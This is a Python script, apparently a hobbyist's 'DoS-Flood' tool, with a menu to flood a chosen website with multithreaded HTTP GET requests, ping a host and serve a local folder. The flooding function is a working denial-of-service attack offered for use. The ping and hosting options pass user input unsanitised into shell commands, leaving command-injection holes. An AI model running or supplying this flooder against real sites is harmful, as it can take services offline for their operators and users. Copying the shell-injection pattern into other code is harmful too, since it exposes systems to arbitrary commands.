import requests
import threading
from colorama import Fore
import pyfiglet
import os
import subprocess
import shutil

print(Fore.LIGHTBLACK_EX + pyfiglet.figlet_format("DoS-Flood", font="big"))
#print(Fore.LIGHTBLACK_EX + """
#░██████╗███████╗████████╗░█████╗░██████╗░██╗░██████╗  ██████╗░░█████╗░░██████╗
#██╔════╝██╔════╝╚══██╔══╝██╔══██╗██╔══██╗██║██╔════╝  ██╔══██╗██╔══██╗██╔════╝
#╚█████╗░█████╗░░░░░██║░░░███████║██████╔╝██║╚█████╗░  ██║░░██║██║░░██║╚█████╗░
#░╚═══██╗██╔══╝░░░░░██║░░░██╔══██║██╔═══╝░██║░╚═══██╗  ██║░░██║██║░░██║░╚═══██╗
#██████╔╝███████╗░░░██║░░░██║░░██║██║░░░░░██║██████╔╝  ██████╔╝╚█████╔╝██████╔╝
#╚═════╝░╚══════╝░░░╚═╝░░░╚═╝░░╚═╝╚═╝░░░░░╚═╝╚═════╝░  ╚═════╝░░╚════╝░╚═════╝░\n""")
print("This DoS tool made by @setapis in tiktok and @luatop1 in guthub, enjoy it!\n")
print("[1] DoS Attack")
print("[2] Check if the site is alive")
print("[3] Host the website in your WiFi")
print("[4] Print commands again")
print("[5] Credits\n")


def run_in_terminal(command: str):  # Run in another terminal
    terminals = [
        ("gnome-terminal", ["gnome-terminal", "--", "bash", "-c", f"{command}; exec bash"]),
        ("konsole", ["konsole", "-e", f"bash -c '{command}; exec bash'"]),
        ("xfce4-terminal", ["xfce4-terminal", "-e", f"bash -c '{command}; exec bash'"]),
        ("lxterminal", ["lxterminal", "-e", f"bash -c '{command}; exec bash'"]),
        ("xterm", ["xterm", "-e", f"{command}; bash"]),
        ("kitty", ["kitty", "bash", "-c", f"{command}; exec bash"]),
        ("alacritty", ["alacritty", "-e", "bash", "-c", f"{command}; exec bash"]),
    ]

    for term, cmd in terminals:
        if shutil.which(term):
            subprocess.Popen(cmd)
            return True

    print("Terminal have not found")
    return False

def attack():
    for i in range(attempts):
        try:
            response = requests.get(url)
            if response.status_code == 200 or response.status_code == 204:
                print(f"Request sent, status: {response.status_code}")
            else:
                print(f"Request didnt sent, status: {response.status_code}")
        except Exception as error:
            print(f"Something went wrong: {error}")

while True:
    command = str(input(":  "))

    if command == "1":
        url = str(input("\nEnter the website adress: "))
        try:
            attempts = int(input("How many requests will be send: "))
            threads = int(input("How many threads will be: "))

            for i in range(threads):
                thread = threading.Thread(target=attack)
                thread.start()
        except:
            print("Enter a number!")
        finally:
            print("")

    elif command == "2":
        url = str(input("Enter the website adress: "))
        print("To stop press Ctrl+C")
        os.system(f"ping -c 3 {url}")

    elif command == "3":
        python_installed = str(input("Do you have python installed? [y,n]: "))

        if python_installed == "y":
            try:
                port = int(input("Enter a port where you want a host website: "))
                try:
                    path = str(input("Enter a path to a your website folder: "))
                    run_in_terminal(f"cd {path} && python -m http.server {port} --bind 127.0.0.1")
                except:
                    print("Error: Wrong path maybe")
                #os.system(f"python -m http.server {port} --bind 127.0.0.1")
            except Exception as error:
                print(f"Error: {error}")
        elif python_installed == "n": print("Go and install python")
        else: print("Error: Enter y or n !")

    elif command == "4":
        print("[1] DoS Attack")
        print("[2] Check if the site is alive")
        print("[3] Host the website in your WiFi")
        print("[4]")
        print("[5] Credits\n")


    elif command == "5":
        print("You can find me in")
        print("TikTok new @setapis")
        print("TikTok old @setapys_blocked")
        print("Github @luatop1")


    else:
        print("Wrong command, try again")